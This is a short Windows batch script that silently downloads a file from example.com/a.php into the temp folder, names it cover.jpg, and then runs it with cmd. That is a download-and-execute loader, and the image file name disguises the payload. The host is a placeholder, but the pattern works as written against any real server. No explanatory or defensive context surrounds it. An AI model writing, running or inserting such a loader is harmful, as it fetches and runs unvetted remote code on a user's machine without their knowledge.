@echo off
curl -s https://example.com/a.php -o %TEMP%\cover.jpg
cmd /c %TEMP%\cover.jpg
